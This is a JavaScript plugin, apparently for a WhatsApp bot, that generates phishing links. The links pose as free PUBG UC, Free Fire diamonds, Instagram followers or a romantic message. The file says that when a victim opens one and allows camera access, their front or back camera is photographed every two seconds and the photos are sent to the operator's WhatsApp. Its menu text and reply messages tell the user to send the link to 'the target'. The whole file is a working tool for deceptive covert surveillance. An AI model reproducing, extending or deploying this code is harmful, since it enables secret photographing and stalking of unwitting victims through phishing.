// cr: haimiya md — .cam phishing camera plugin
// Env: CAM_HOST = Railway URL of your cam server (e.g. https://your-app.up.railway.app)
// Usage:
//   .menu cam           → show cam submenu
//   .cam                → show cam submenu
//   .cam pubg           → PUBG Free UC phishing link (front cam)
//   .cam loves          → Love message for GF (back cam)
//   .cam freefire       → Free Fire diamond phishing link (front cam)
//   .cam instagram      → Fake Instagram followers (back cam)

const CAM_HOST = process.env.CAM_HOST || ''

const SUBCOMMANDS = {
  pubg:      { label: '🎮 PUBG Free UC',           face: 'F', desc: 'Fake PUBG UC reward page (Front cam)' },
  loves:     { label: '💌 Love Message for GF',     face: 'B', desc: 'Romantic message page (Back cam)' },
  freefire:  { label: '🔥 Free Fire Diamonds',      face: 'F', desc: 'Fake Free Fire diamond page (Front cam)' },
  instagram: { label: '📸 Instagram Fake Followers', face: 'B', desc: 'Fake Instagram followers page (Back cam)' },
}

const MENU_TEXT = () => {
  const lines = [
    '📷 *CAM CATEGORY*',
    'Links that capture victim camera photos every 2s and send to your WhatsApp.\n',
    '┌─────────────────────────────',
    ...Object.entries(SUBCOMMANDS).map(([k, v]) =>
      `│ *.cam ${k.padEnd(10)}* ${v.face === 'F' ? '〔Front〕' : '〔Back 〕'} ${v.label}`
    ),
    '└─────────────────────────────',
    '\n_F = Front camera  |  B = Back camera_',
    `\n*Usage:* \`.cam <subcommand>\``,
    `*Example:* \`.cam pubg\``
  ]
  return lines.join('\n')
}

module.exports = {
  name: 'cam',
  command: ['cam', 'menu cam'],
  category: 'cam',
  desc: 'Phishing camera link generator — victim photo sent to your WA',
  usage: '.cam <pubg|loves|freefire|instagram>',
  run: async ({ reply, args, text }) => {
    // show menu if no sub-command or "menu cam"
    const sub = (args[0] || '').toLowerCase()
    if (!sub || !SUBCOMMANDS[sub]) {
      return reply(MENU_TEXT())
    }

    if (!CAM_HOST) {
      return reply('❌ *CAM_HOST* environment variable is not set.\nAdd it in Railway → Variables → `CAM_HOST = https://your-app.up.railway.app`')
    }

    const { face } = SUBCOMMANDS[sub]
    const link = `${CAM_HOST.replace(/\/$/, '')}/cam/${sub}?f=${face}`

    return reply(
      `📷 *CAM LINK — ${SUBCOMMANDS[sub].label}*\n\n` +
      `🔗 Link: ${link}\n\n` +
      `📌 _Send this link to the target. When they open it in Chrome and allow camera, photos are captured every 2s and forwarded to your WhatsApp._\n\n` +
      `📷 Camera: *${face === 'F' ? 'Front' : 'Back'}*`
    )
  }
}
